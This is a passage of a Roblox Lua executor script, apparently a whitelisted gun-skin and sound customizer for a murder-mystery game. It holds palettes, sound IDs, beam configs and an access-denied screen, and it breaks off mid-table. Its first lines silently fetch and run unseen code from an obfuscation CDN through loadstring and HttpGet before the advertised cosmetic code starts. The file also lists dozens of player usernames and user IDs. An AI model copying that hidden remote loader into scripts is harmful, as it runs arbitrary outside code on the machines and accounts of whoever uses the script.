pcall(function()
	loadstring(game:HttpGet("https://cdn.luaprotect.dev/u/232bd3/jk7ZD0ufO2S_1THO"))()
end)

--========================================================
-- ANTONMVTWIN + OBLIVION SCOPE EXACT PRINT CONFIG
-- RECOLOR SCOPE + FROSTBITE (MATRIX SCOPE)
-- MATRIX / GINGER / HARV / POWER SCOPE / KITTY SCOPE + MMS
-- CUSTOM SHOT & RELOAD SOUNDS + DMELS 3D + ATTACHED LEFT 3D PREVIEW
-- CUSTOM TEXTURE & BEAM PANEL + CENTER DRAGGABLE OPEN BUTTON
-- TURQUOISE / TEAL / WHITE THEME
--========================================================

local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local SoundService = game:GetService("SoundService")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local Debris = game:GetService("Debris")

local player = Players.LocalPlayer

--========================================================
-- WHITELIST CONFIGURATION
--========================================================

local ALLOWED_IDS = {
	3293685732, 4670096697, 7695473173, 5009875472, 9998372366,
	4108899606, 3018355903, 11564720365, 5771518336, 7251368903,
	7701613986, 2944620855, 8266154165, 4301349397, 7593605026,
	11207334181, 3903207122, 1305835722, 7821936805, 11207812993,
	11570858243, 3437380853, 9351312377, 10970955463, 11215419140,
	10739119332, 2058676908, 3597760069, 5164330681, 10117239387,
	11315555024, 11134140590, 3719169871, 11393266375,
	10469699690, 7044731763, 8421090305, 4858131248, 11409515776,
	11344672433, 11912595662, 7067210756, 10423622648, 11922571212,
	11053780324, 5215090291, 4057849817, 11233917255,
	11264975392, 8409030310, 8637213968, 4536475777, 11841195742,
	8894530343, 3570626747, 11447825822, 8221629134, 3600868861,
	11550952431, 11319466789, 11244556846, 11971670565, 11599742783,

	-- NEW USERS
	3682036458,
	3687682581,
	8371739489,
	9998028045
}

local ALLOWED_NAMES = {
	"chiclao1", "juguemoos3", "hdhrrhrhhjrrjrj", "8_ia20",
	"rs_bynnah", "eli300600", "tozety45", "antoniommvnz",
	"linda_2597u7", "cocopuffer72", "antoniozinn2", "sol4erxvr",
	"elfino300021", "achusi78", "hi1235010", "harts1234giles",
	"kanaaruii", "ttlvls", "123jessica2022", "lulzlarp",
	"gudumax666x", "lylyemxinhsayhi1", "xanhzxanhz", "realmicahfx",
	"duskc167", "lovelygirl28123", "ba_n874", "wzxjoao_1",
	"yass_ew", "fjkekrjrkeleke", "asesuasf", "miguelmsdp",
	"manuqueamacoxinha", "mirella_00123502", "ilove_tigrinh",
	"fifikamahh", "kwitypae", "wondertea23", "b9gdqn",
	"its_jayrelle2", "denispeni83", "blazevpx", "agacnb12",
	"twink_6767u505", "6767u505", "snjsjsjsjwuaywywysya",
	"huggywuggyyy889", "duskc167back", "roblox_robouochat456",
	"kwitypae29", "22maksi1", "daniel31saa", "sapinho0875",
	"thereal_jane124", "parad9ise", "vessifyss", "b92b08a",
	"tawa_gg123", "davisouw0", "nvx4ee", "guttyzombie",
	"imjsagirl1238", "harlyskibidi67", "a92e08b", "8_a20jeje",

	-- NEW USERS
	"MystxeryMM2",
	"Kauazinho1460",
	"Slk_migkkj",
	"Samuel124838383"
}

local EXPECTED_ID_COUNT = 67
local EXPECTED_NAME_COUNT = 69

local allowedIdLookup = {}
local allowedNameLookup = {}

for _, userId in ipairs(ALLOWED_IDS) do
	allowedIdLookup[userId] = true
end

for _, username in ipairs(ALLOWED_NAMES) do
	allowedNameLookup[string.lower(username)] = true
end

local function isWhitelisted()
	if allowedIdLookup[player.UserId] then
		return true
	end

	if allowedNameLookup[string.lower(player.Name)] then
		return true
	end

	return false
end

--========================================================
-- PALETTE (TURQUOISE, TEAL & WHITE ONLY)
--========================================================

local PALETTE = {
	Teal = Color3.fromRGB(0, 128, 128),
	DeepTeal = Color3.fromRGB(0, 92, 96),
	Turquoise = Color3.fromRGB(64, 224, 208),
	BrightTurquoise = Color3.fromRGB(115, 240, 228),
	White = Color3.fromRGB(255, 255, 255),
	SoftWhite = Color3.fromRGB(238, 252, 251)
}

--========================================================
-- ACCESS DENIED SCREEN (TURQUOISE / TEAL / WHITE)
--========================================================

local function showAccessDenied()
	local playerGui = player:WaitForChild("PlayerGui")

	local deniedGui = Instance.new("ScreenGui")
	deniedGui.Name = "AntonAccessDenied"
	deniedGui.ResetOnSpawn = false
	deniedGui.IgnoreGuiInset = true
	deniedGui.DisplayOrder = 999999
	deniedGui.Parent = playerGui

	local background = Instance.new("Frame")
	background.Size = UDim2.fromScale(1, 1)
	background.BackgroundColor3 = PALETTE.DeepTeal
	background.BackgroundTransparency = 0.25
	background.BorderSizePixel = 0
	background.Parent = deniedGui

	local panel = Instance.new("Frame")
	panel.AnchorPoint = Vector2.new(0.5, 0.5)
	panel.Position = UDim2.fromScale(0.5, 0.5)
	panel.Size = UDim2.fromOffset(300, 155)
	panel.BackgroundColor3 = PALETTE.Teal
	panel.BorderSizePixel = 0
	panel.Parent = background

	Instance.new("UICorner", panel).CornerRadius = UDim.new(0, 16)

	local outline = Instance.new("UIStroke")
	outline.Color = PALETTE.White
	outline.Thickness = 2
	outline.Parent = panel

	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(1, -20, 0, 35)
	title.Position = UDim2.fromOffset(10, 12)
	title.BackgroundTransparency = 1
	title.Text = "ACCESS DENIED"
	title.TextColor3 = PALETTE.White
	title.TextSize = 22
	title.Font = Enum.Font.GothamBold
	title.Parent = panel

	local message = Instance.new("TextLabel")
	message.Size = UDim2.new(1, -30, 0, 55)
	message.Position = UDim2.fromOffset(15, 53)
	message.BackgroundTransparency = 1
	message.Text = "You are not on the whitelist.\nYou cannot use this script."
	message.TextColor3 = PALETTE.SoftWhite
	message.TextSize = 14
	message.Font = Enum.Font.Gotham
	message.TextWrapped = true
	message.Parent = panel

	local footer = Instance.new("TextLabel")
	footer.Size = UDim2.new(1, -20, 0, 20)
	footer.Position = UDim2.fromOffset(10, 122)
	footer.BackgroundTransparency = 1
	footer.Text = "ANTONMVTWIN | WHITELIST PROTECTION"
	footer.TextColor3 = PALETTE.Turquoise
	footer.TextSize = 9
	footer.Font = Enum.Font.Gotham
	footer.Parent = panel

	task.delay(5, function()
		if deniedGui and deniedGui.Parent then
			local fade = TweenService:Create(
				background,
				TweenInfo.new(0.4),
				{BackgroundTransparency = 1}
			)
			fade:Play()

			for _, object in ipairs(deniedGui:GetDescendants()) do
				if object:IsA("GuiObject") then
					pcall(function()
						TweenService:Create(
							object,
							TweenInfo.new(0.4),
							{BackgroundTransparency = 1}
						):Play()
					end)
				end
			end

			task.wait(0.5)
			if deniedGui then
				deniedGui:Destroy()
			end
		end
	end)
end

if not isWhitelisted() then
	showAccessDenied()
	warn("[ANTONMVTWIN] Access denied: player is not whitelisted.")
	return
end

--========================================================
-- ANTI-TAMPER INTEGRITY CHECK
--========================================================

local TAMPER_CONSTANTS = {
	ScriptName = "ANTONMVTWIN",
	ScriptVersion = "RECOLOR_SCOPE_V1",
	ProtectionKey = "@ace_gef"
}

local EXPECTED_CONSTANTS = {
	ScriptName = "ANTONMVTWIN",
	ScriptVersion = "RECOLOR_SCOPE_V1",
	ProtectionKey = "@ace_gef"
}

local function verifyIntegrity()
	for key, expectedValue in pairs(EXPECTED_CONSTANTS) do
		if TAMPER_CONSTANTS[key] ~= expectedValue then
			warn("[ANTONMVTWIN] Constant mismatch: " .. key)
			return false
		end
	end

	for key in pairs(TAMPER_CONSTANTS) do
		if EXPECTED_CONSTANTS[key] == nil then
			warn("[ANTONMVTWIN] Unexpected constant detected.")
			return false
		end
	end

	if #ALLOWED_IDS ~= EXPECTED_ID_COUNT then
		warn("[ANTONMVTWIN] Whitelist ID count mismatch.")
		return false
	end

	if #ALLOWED_NAMES ~= EXPECTED_NAME_COUNT then
		warn("[ANTONMVTWIN] Whitelist username count mismatch.")
		return false
	end

	local idCount = 0
	for _ in pairs(allowedIdLookup) do
		idCount += 1
	end
	if idCount ~= EXPECTED_ID_COUNT then
		warn("[ANTONMVTWIN] ID lookup integrity failed.")
		return false
	end

	local nameCount = 0
	for _ in pairs(allowedNameLookup) do
		nameCount += 1
	end
	if nameCount ~= EXPECTED_NAME_COUNT then
		warn("[ANTONMVTWIN] Username lookup integrity failed.")
		return false
	end

	local requiredIds = {3682036458, 3687682581, 8371739489, 9998028045}
	for _, reqId in ipairs(requiredIds) do
		if not allowedIdLookup[reqId] then
			warn("[ANTONMVTWIN] Missing whitelist ID: " .. tostring(reqId))
			return false
		end
	end

	local requiredNames = {"mystxerymm2", "kauazinho1460", "slk_migkkj", "samuel124838383"}
	for _, reqName in ipairs(requiredNames) do
		if not allowedNameLookup[reqName] then
			warn("[ANTONMVTWIN] Missing whitelist username: " .. reqName)
			return false
		end
	end

	return true
end

if not verifyIntegrity() then
	warn("[ANTONMVTWIN] Integrity check failed.")
	return
end

--========================================================
-- SAFE ANTI-LOGGER CHECKS
--========================================================

local ANTI_LOGGER_ENABLED = true

local function safeAntiLoggerCheck()
	if not ANTI_LOGGER_ENABLED then
		return true
	end

	local success = pcall(function()
		assert(game ~= nil, "Game service unavailable")
		assert(Players ~= nil, "Players service unavailable")
		assert(player ~= nil, "Local player unavailable")
		assert(player.Parent == Players, "Invalid player reference")
	end)

	if not success then
		warn("[ANTONMVTWIN] Safe runtime integrity check failed.")
		return false
	end

	return true
end

if not safeAntiLoggerCheck() then
	return
end

--========================================================
-- PLAYER GUI & CORE VARIABLES
--========================================================

local PlayerGui = player:WaitForChild("PlayerGui")

local WHITE = PALETTE.White
local GUN_NAME = "Gun"
local DISPLAY_NAME = "GunDisplay"

local CHAIN_PULSE_STYLES = {
	ChampulseScope = true,
	["GOLDCHAMPULSE!SCOPE"] = true,
	["DIAMONDCHAMPULSE!SCOPE"] = true,
	["FENIXCHAMPULSE!SCOPE"] = true,
	["OBISIDIANCHAMPULSE!SCOPE"] = true,
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = true,
	["BRONZECHAMPULSE!SCOPE"] = true,
	["SILVERCHAMPULSE!SCOPE"] = true
}

local function isChainPulseStyle(styleName)
	return CHAIN_PULSE_STYLES[styleName] == true
end

-- Backpack Icons dedicados (Tool.TextureId)
local BACKPACK_ICONS = {
	OblivionScope = "rbxassetid://91695023262275",
	ChampulseScope = "rbxassetid://90109792661233",
	["GOLDCHAMPULSE!SCOPE"] = "rbxassetid://87379314418977",
	["DIAMONDCHAMPULSE!SCOPE"] = "rbxassetid://86949484266607",
	["FENIXCHAMPULSE!SCOPE"] = "rbxassetid://105187724899556",
	["OBISIDIANCHAMPULSE!SCOPE"] = "rbxassetid://76625523748415",
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = "rbxassetid://137364034624975",
	["BRONZECHAMPULSE!SCOPE"] = "rbxassetid://87799595929771",
	["SILVERCHAMPULSE!SCOPE"] = "rbxassetid://120652967087741",
	CrimsonScope = "rbxassetid://17590727852",
	MatrixScope = "rbxassetid://91695023262275",
	VoidScope = "rbxassetid://91695023262275",
	Frostbite = "rbxassetid://16039496957",
	HalloweenScope = "rbxassetid://75792626694167",
	ChristmasScope = "rbxassetid://97604704108649",
	NapolitanScope = "rbxassetid://87631357270511",
	ValentineScope = "rbxassetid://71395347833765",
	ChromaVectorFlourishScope = "rbxassetid://137966558398622",
	AlienScope = "rbxassetid://133298833394967"
}

local currentStyle = "Normal"
local customizerEnabled = true
local champulseShotCounter = 0
local voidShotSequence = 0

local customBeamOverride = {
	enabled = false,
	textureId = "",
	color = PALETTE.Turquoise,
	width = 0.25,
	curve = 0,
	speed = 1
}

local refreshPreview
local applyCustomBeamToTarget

--========================================================
-- PANEL & AUDIO CONFIGURATION
--========================================================

local LAYOUT_IMAGE = "rbxassetid://77201289642598"
local OPEN_IMAGE = "rbxassetid://128039599423275"
local PREVIEW_BOW_BORDER_IMAGE = "rbxassetid://106774839026832"

local WINK_OPEN_SOUND = "rbxassetid://117344905349272"
local CLICK_SOUND = "rbxassetid://113833803825898"
local OBLIVION_SHOT_SOUND = "rbxassetid://71947288327190"
local OBLIVION_RELOAD_SOUND = "rbxassetid://6419072836"
local CHAMPULSE_SHOT_SOUND = "rbxassetid://124532363211875"
local CHAMPULSE_RELOAD_SOUND = "rbxassetid://6648991885"
local CHRISTMAS_SHOT_SOUND = "rbxassetid://115202119556297"
local POCHACCO_SHOT_SOUND = "rbxassetid://3634981288"
local EASTER_SHOT_SOUND = "rbxassetid://124417676343735"
local SLIME_SHOT_SOUND = "rbxassetid://75221355097604"

local OBLIVION_CONFIG = {
	Mesh = "rbxassetid://2909669397",
	Texture = "rbxassetid://135381480398132",
	ShotSound = OBLIVION_SHOT_SOUND,
	ReloadSound = OBLIVION_RELOAD_SOUND,
	FireTexture = "rbxassetid://11534281007",
	SparklesTexture = "rbxassetid://7673945261",
	FireColor = ColorSequence.new(
		Color3.fromRGB(255, 53, 3),
		Color3.fromRGB(255, 53, 3)
	),
	SparklesColor = ColorSequence.new(
		Color3.fromRGB(255, 85, 0),
		Color3.fromRGB(141, 47, 0)
	),
	TrailColor = ColorSequence.new(
		Color3.fromRGB(255, 85, 0),
		Color3.fromRGB(255, 85, 0)
	),
	Beam = {
		Name = "CustomBeam",
		TextureMode = Enum.TextureMode.Stretch,
		TextureLength = 1.00,
		TextureSpeed = 1.00,
		Width0 = 0.20,
		Width1 = 0.20,
		CurveSize0 = 0.00,
		CurveSize1 = 0.00,
		Segments = 10,
		FaceCamera = false,
		LightEmission = 0.50,
		LightInfluence = 0.00,
		Enabled = true,
		Color = ColorSequence.new(
			Color3.fromRGB(255, 85, 0),
			Color3.fromRGB(255, 85, 0)
		),
		Transparency = NumberSequence.new(0)
	}
}

--========================================================
-- FROSTBITE (MATRIX SCOPE / VOID SCOPE) CONFIG
--========================================================

local FROSTBITE_BEAM_COLOR = ColorSequence.new({
	ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(0.55, Color3.fromRGB(179, 255, 255)),
	ColorSequenceKeypoint.new(1.00, Color3.fromRGB(0, 170, 255))
})

local FROSTBITE_CONFIG = {
	MeshTexture = "rbxassetid://16039496957",
	AuroraWakeTexture = "rbxassetid://12187014058",
	SnowCrystalsTexture = "rbxassetid://79798126499479",
	FrostVaporTexture = "rbxassetid://70868826201760",
	Star64Texture = "rbxassetid://16039496957",
	AuroraWakeColor = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(235, 252, 255)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(179, 255, 255)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(120, 215, 255))
	}),
	FrostVaporColor = ColorSequence.new({
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(220, 250, 255)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(130, 220, 255))
	}),
	AuroraFadeInterval = 0.000007,
	SnowCrystalsPerSide = 3,
	SnowCrystalsEmitInterval = 0.45,
	Star64RotationSpeed = 16,
	Star64ZoomAmplitude = 0.05,
	Star64ZoomSpeed = 1.6,
	Beams = {
		"rbxassetid://18339618281",
		"rbxassetid://16220678473",
		"rbxassetid://15586548169"
	}
}

--========================================================
-- SPECIAL TEXTURED BEAM, IMPACT STICKER & DECORATION MODEL CONFIGS
--========================================================

local SPECIAL_SCOPE_CONFIGS = {
	EasterScope = {
		BeamTexture = "rbxassetid://122626820660797",
		DecorationModelId = "rbxassetid://11791761856",
		DecorationOffset = Vector3.new(0, 0, 0),
		DecorationScale = 1.15,
		HasRicochet = true,
		HasCuteShotBurst = true
	},
	Slimescope = {
		BeamTexture = "rbxassetid://13510998982",
		DecorationModelId = nil,
		DecorationOffset = Vector3.zero,
		DecorationScale = 1,
		HasRicochet = true,
		HasCuteShotBurst = true
	},
	ChromaVectorFlourishScope = {
		BeamTexture = "rbxassetid://965496596",
		ImpactTexture = "rbxassetid://9956997007",
		DecorationModelId = nil,
		DecorationOffset = Vector3.zero,
		DecorationScale = 1,
		HasRicochet = false,
		HasCuteShotBurst = false
	},
	VectorFlourishScope = {
		BeamTexture = nil,
		ImpactTexture = "rbxassetid://78222851582345",
		DecorationModelId = nil,
		DecorationOffset = Vector3.zero,
		DecorationScale = 1,
		HasRicochet = false,
		HasCuteShotBurst = false
	}
}

--========================================================
-- UI AUDIO (WINK ON OPEN & CLICK SOUND)
--========================================================

local uiSoundFolder = SoundService:FindFirstChild("AntonUIAudio") or Instance.new("Folder")
uiSoundFolder.Name = "AntonUIAudio"
uiSoundFolder.Parent = SoundService

local winkSound = uiSoundFolder:FindFirstChild("WinkSound") or Instance.new("Sound")
winkSound.Name = "WinkSound"
winkSound.SoundId = WINK_OPEN_SOUND
winkSound.Volume = 0.85
winkSound.Parent = uiSoundFolder

local clickSound = uiSoundFolder:FindFirstChild("ClickSound") or Instance.new("Sound")
clickSound.Name = "ClickSound"
clickSound.SoundId = CLICK_SOUND
clickSound.Volume = 0.60
clickSound.Parent = uiSoundFolder

local function playWinkSound()
	pcall(function()
		winkSound:Stop()
		winkSound.SoundId = WINK_OPEN_SOUND
		winkSound:Play()
	end)
end

local function playClickSound()
	pcall(function()
		clickSound:Stop()
		clickSound:Play()
	end)
end

--========================================================
-- CRIMSONSCOPE
--========================================================

local CRIMSON_CONFIG = {
	Name = "CrimsonScope",
	BackpackIcon = "rbxassetid://17590727852",
	HandleColor = Color3.fromRGB(224, 25, 57),
	Mesh = "rbxassetid://15374602183",
	Texture = "rbxassetid://17590727852",
	GripPosition = Vector3.new(0, -0.399998993, 0.899999976),
	Sounds = {
		Gunshot = "rbxassetid://17871250897",
		Reload = "rbxassetid://77596023570343",
		Kill = "rbxassetid://132943173460930"
	},
	SoundVolumes = {
		Gunshot = 0.80,
		Reload = 0.00,
		Kill = 0.70
	},
	Beam = {
		Name = "CustomBeam",
		TextureMode = Enum.TextureMode.Stretch,
		TextureLength = 1.00,
		TextureSpeed = 0.00,
		Width0 = 0.00,
		Width1 = 0.00,
		CurveSize0 = 0.00,
		CurveSize1 = 0.00,
		Segments = 10,
		FaceCamera = false,
		LightEmission = 1.00,
		LightInfluence = 0.00,
		Enabled = true,
		Color = ColorSequence.new(
			Color3.fromRGB(224, 25, 57),
			Color3.fromRGB(224, 25, 57)
		),
		Transparency = NumberSequence.new(1)
	},
	Animations = {
		Shoot = "rbxassetid://124281955370937",
		Reload = "rbxassetid://127786188145385",
		VGHoldMMV = "rbxassetid://134818020160275",
		VGHoldMM2 = "rbxassetid://15666234025"
	}
}

--========================================================
-- CUSTOM SHOT & RELOAD SOUNDS (CHAIN PULSE INHERITS ORIGINAL)
--========================================================

local SCOPE_CUSTOM_SHOT_SOUNDS = {
	PomPomPurinScope = "rbxassetid://93651577964545",
	HallowHelloKittyScope = "rbxassetid://109075387966089",
	MyMelodyScope = "rbxassetid://74778151307789",
	HatsuneMikuScope = "rbxassetid://77510151177719",
	PochaccoScope = POCHACCO_SHOT_SOUND,
	HappyNewYearScope = POCHACCO_SHOT_SOUND,
	ChristmasScope = CHRISTMAS_SHOT_SOUND,
	GingerChristmasScope = CHRISTMAS_SHOT_SOUND,
	EasterScope = EASTER_SHOT_SOUND,
	Slimescope = SLIME_SHOT_SOUND,
	ChampulseScope = CHAMPULSE_SHOT_SOUND,
	["GOLDCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["DIAMONDCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["FENIXCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["OBISIDIANCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["BRONZECHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	["SILVERCHAMPULSE!SCOPE"] = CHAMPULSE_SHOT_SOUND,
	Rosescope = "rbxassetid://132943173460930",
	MoeKawaiiScope = "rbxassetid://132943173460930",
	SummerAquaScope = "rbxassetid://83673781452193",
	KeroppiScope = "rbxassetid://133156115056475",
	KaseneTetoScope = "rbxassetid://140209514807090",
	BratzMaruScope = "rbxassetid://131340586597360",
	FiliaScope = "rbxassetid://130215756597524",
	PusheenScope = "rbxassetid://123968718901555",
	UnicornPusheenScope = "rbxassetid://123968718901555",
	TuxedoSamScope = "rbxassetid://123968718901555",
	TuxedoSamScopeV2 = "rbxassetid://123968718901555",
	FrutigerAeroScopeV1 = "rbxassetid://83673781452193",
	FrutigerAeroScopeV2 = "rbxassetid://83673781452193",
	NapolitanScope = "rbxassetid://109075387966089",
	NapolitanGingerScope = "rbxassetid://109075387966089",
	VectorFlourishScope = "rbxassetid://123968718901555",
	KuromiScope = "rbxassetid://121267410571483",
	OblivionScope = OBLIVION_SHOT_SOUND,
	Lovescope = "rbxassetid://108035456609498",
	Skibidiscope = "rbxassetid://103586496169797"
}

local SCOPE_CUSTOM_RELOAD_SOUNDS = {
	OblivionScope = OBLIVION_RELOAD_SOUND,
	ChampulseScope = CHAMPULSE_RELOAD_SOUND,
	["GOLDCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["DIAMONDCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["FENIXCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["OBISIDIANCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["BRONZECHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND,
	["SILVERCHAMPULSE!SCOPE"] = CHAMPULSE_RELOAD_SOUND
}

local SCOPE_SHOT_SOUND_VOLUMES = {
	HallowHelloKittyScope = 0.70,
	MyMelodyScope = 0.70,
	NapolitanScope = 0.70,
	NapolitanGingerScope = 0.70,
	OblivionScope = 1.00,
	ChampulseScope = 0.95,
	["GOLDCHAMPULSE!SCOPE"] = 0.95,
	["DIAMONDCHAMPULSE!SCOPE"] = 0.95,
	["FENIXCHAMPULSE!SCOPE"] = 0.95,
	["OBISIDIANCHAMPULSE!SCOPE"] = 0.95,
	["QUARTZAMETHYSTCHAMPULSE!SCOPE"] = 0.95,
	["BRONZECHAMPULSE!SCOPE"] = 0.95,
	["SILVERCHAMPULSE!SCOPE"] = 0.95,
	EasterScope = 0.90,
	Slimescope = 0.90,
	ChristmasScope = 0.80,
	GingerChristmasScope = 0.80,
	HappyNewYearScope = 0.80,
	PochaccoScope = 0.80,
	Lovescope = 0.70,
	Skibidiscope = 0.70
}

local function getStyleShotSound(styleName)
	if isChainPulseStyle(styleName) then
		return CHAMPULSE_SHOT_SOUND
	end
	return SCOPE_CUSTOM_SHOT_SOUNDS[styleName]
end

local function getStyleReloadSound(styleName)
	if isChainPulseStyle(styleName) then
		return CHAMPULSE_RELOAD_SOUND
	end
	return SCOPE_CUSTOM_RELOAD_SOUNDS[styleName]
end

local function getStyleShotVolume(styleName)
	if isChainPulseStyle(styleName) then
		return SCOPE_SHOT_SOUND_VOLUMES[styleName] or 0.95
	end
	return SCOPE_SHOT_SOUND_VOLUMES[styleName] or 1
end

local customOverlaySound = Instance.new("Sound")
customOverlaySound.Name = "Ant_CustomShotOverlay"
customOverlaySound.Volume = 1
customOverlaySound.Parent = SoundService

local customReloadOverlaySound = Instance.new("Sound")
customReloadOverlaySound.Name = "Ant_CustomReloadOverlay"
customReloadOverlaySound.Volume = 1
customReloadOverlaySound.Parent = SoundService

local savedShotSounds = {}
local hookedShotSounds = setmetatable({}, {__mode = "k"})
local hookedReloadSounds = setmetatable({}, {__mode = "k"})
local lastShotTime = 0
local lastReloadTime = 0
local onRealShotFired

local function hasRicochetEnabled(styleName)
	return styleName == "OblivionScope"
		or (SPECIAL_SCOPE_CONFIGS[styleName] ~= nil and SPECIAL_SCOPE_CONFIGS[styleName].HasRicochet == true)
end

local function hasCuteShotBurstEnabled(styleName)
	return SPECIAL_SCOPE_CONFIGS[styleName] ~= nil and SPECIAL_SCOPE_CONFIGS[styleName].HasCuteShotBurst == true
end

local function hasImpactDecalEnabled(styleName)
	return SPECIAL_SCOPE_CONFIGS[styleName] ~= nil and SPECIAL_SCOPE_CONFIGS[styleName].ImpactTexture ~= nil
end

local function isReloadSoundObject(obj)
	if not obj or not obj:IsA("Sound") then
		return false
	end

	if obj == customOverlaySound or obj == customReloadOverlaySound or obj == winkSound or obj == clickSound then
		return false
	end

	local lowerName = string.lower(obj.Name)
	return string.find(lowerName, "reload", 1, true) ~= nil
		or string.find(lowerName, "refill", 1, true) ~= nil
		or string.find(lowerName, "cock", 1, true) ~= nil
		or string.find(lowerName, "pump", 1, true) ~= nil
		or string.find(lowerName, "bolt", 1, true) ~= nil
		or string.find(lowerName, "chamber", 1, true) ~= nil
end

local function isShotSoundObject(obj)
	if not obj or not obj:IsA("Sound") then
		return false
	end

	if obj == customOverlaySound or obj == customReloadOverlaySound or obj == winkSound or obj == clickSound then
		return false
	end

	if isReloadSoundObject(obj) then
		return false
	end

	local lowerName = string.lower(obj.Name)
	if string.find(lowerName, "equip", 1, true) or string.find(lowerName, "kill", 1, true) then
		return false
	end

	return lowerName == "altsound"
		or lowerName == "gunshot"
		or string.find(lowerName, "gunshot", 1, true) ~= nil
		or string.find(lowerName, "shoot", 1, true) ~= nil
		or string.find(lowerName, "shot", 1, true) ~= nil
		or string.find(lowerName, "fire", 1, true) ~= nil
end

local function playCustomShotOverlay(soundId, volume)
	if not soundId then
		return
	end

	local now = os.clock()
	if now - lastShotTime < 0.08 then
		return
	end
	lastShotTime = now

	pcall(function()
		customOverlaySound:Stop()
		customOverlaySound.SoundId = soundId
		customOverlaySound.Volume = volume or 1
		customOverlaySound:Play()
	end)
end

local function playCustomReloadOverlay(soundId, volume)
	if not soundId then
		return
	end

	local now = os.clock()
	if now - lastReloadTime < 0.25 then
		return
	end
	lastReloadTime = now

	pcall(function()
		customReloadOverlaySound:Stop()
		customReloadOverlaySound.SoundId = soundId
		customReloadOverlaySound.Volume = volume or 1
		customReloadOverlaySound:Play()
	end)
end

local function restoreShotSounds()
	for snd, original in pairs(savedShotSounds) do
		if snd and snd.Parent then
			pcall(function()
				snd.SoundId = original.SoundId
				snd.Volume = original.Volume
			end)
		end
		savedShotSounds[snd] = nil
	end

	pcall(function()
		customOverlaySound:Stop()
		customReloadOverlaySound:Stop()
	end)

	lastShotTime = 0
	lastReloadTime = 0
end

local function applyReloadSoundSwapAndMute(snd)
	if not snd or not snd.Parent or not isReloadSoundObject(snd) then
		return
	end

	local targetReloadId = getStyleReloadSound(currentStyle)
	if not targetReloadId then
		return
	end

	if not savedShotSounds[snd] then
		savedShotSounds[snd] = {
			SoundId = snd.SoundId,
			Volume = snd.Volume
		}
	end

	if not hookedReloadSounds[snd] then
		hookedReloadSounds[snd] = true

		snd.Played:Connect(function()
			local activeReloadSound = getStyleReloadSound(currentStyle)
			if not customizerEnabled or not activeReloadSound then
				return
			end

			pcall(function()
				snd.SoundId = activeReloadSound
				snd.Volume = 0
			end)

			playCustomReloadOverlay(activeReloadSound, 1)
		end)

		snd.Destroying:Connect(function()
			savedShotSounds[snd] = nil
			hookedReloadSounds[snd] = nil
		end)
	end

	pcall(function()
		snd.SoundId = targetReloadId
		snd.Volume = 0
	end)
end

local function applySoundSwapAndMute(snd)
	if not snd or not snd.Parent or not isShotSoundObject(snd) then
		return
	end

	local targetSoundId = getStyleShotSound(currentStyle)
	if not targetSoundId then
		return
	end

	if not savedShotSounds[snd] then
		savedShotSounds[snd] = {
			SoundId = snd.SoundId,
			Volume = snd.Volume
		}
	end

	if not hookedShotSounds[snd] then
		hookedShotSounds[snd] = true

		snd.Played:Connect(function()
			if ((hasRicochetEnabled(currentStyle) or hasCuteShotBurstEnabled(currentStyle) or hasImpactDecalEnabled(currentStyle)) or isChainPulseStyle(currentStyle)) and customizerEnabled and onRealShotFired then
				task.defer(onRealShotFired)
			end

			local activeSound = getStyleShotSound(currentStyle)
			if not customizerEnabled or not activeSound then
				return
			end

			pcall(function()
				snd.Volume = 0
			end)

			playCustomShotOverlay(
				activeSound,
				getStyleShotVolume(currentStyle)
			)
		end)

		snd.Destroying:Connect(function()
			savedShotSounds[snd] = nil
			hookedShotSounds[snd] = nil
		end)
	end

	pcall(function()
		snd.SoundId = targetSoundId
		snd.Volume = 0
	end)
end

local function syncAudioState(container)
	if not container or not container.Parent then
		return
	end

	if getStyleReloadSound(currentStyle) then
		for _, desc in ipairs(container:GetDescendants()) do
			if isReloadSoundObject(desc) then
				applyReloadSoundSwapAndMute(desc)
			end
		end
	end

	if not getStyleShotSound(currentStyle) then
		return
	end

	for _, desc in ipairs(container:GetDescendants()) do
		if isShotSoundObject(desc) then
			applySoundSwapAndMute(desc)
		end
	end
end

--========================================================
-- COLORS
--========================================================

local RGB = {
	Purple = {115, 35, 170},
	RedScope = {170, 0, 0},
	BlueScope = {20, 45, 110},
	RainbowScope = {255, 100, 200},
	GoldScope = {255, 215, 0},
	Rosescope = {255, 105, 180},
	WhiteScope = {255, 255, 255},
	WhiteScope2 = {255, 255, 255},
	GhostScope = {255, 255, 255},
	BrownScope = {120, 75, 45},
	GreenScope = {60, 200, 95},
	TealScope = {0, 165, 160},
	HalloweenScope = {255, 120, 25},
	GalaxyScope = {110, 65, 220},
	AlienScope = {95, 255, 115},
	ValentineScope = {255, 95, 155},
	ChromaVectorFlourishScope = {64, 224, 208},
	PawScope = {235, 145, 190},
	CyberScope = {0, 230, 220},
	HappyNewYearScope = {255, 215, 90},
	LadyNoir = {200, 30, 90},
	RainbowDashScope = {0, 200, 255},
	PomPomPurinScope = {255, 200, 120},
	MyMelodyScope = {255, 150, 200},
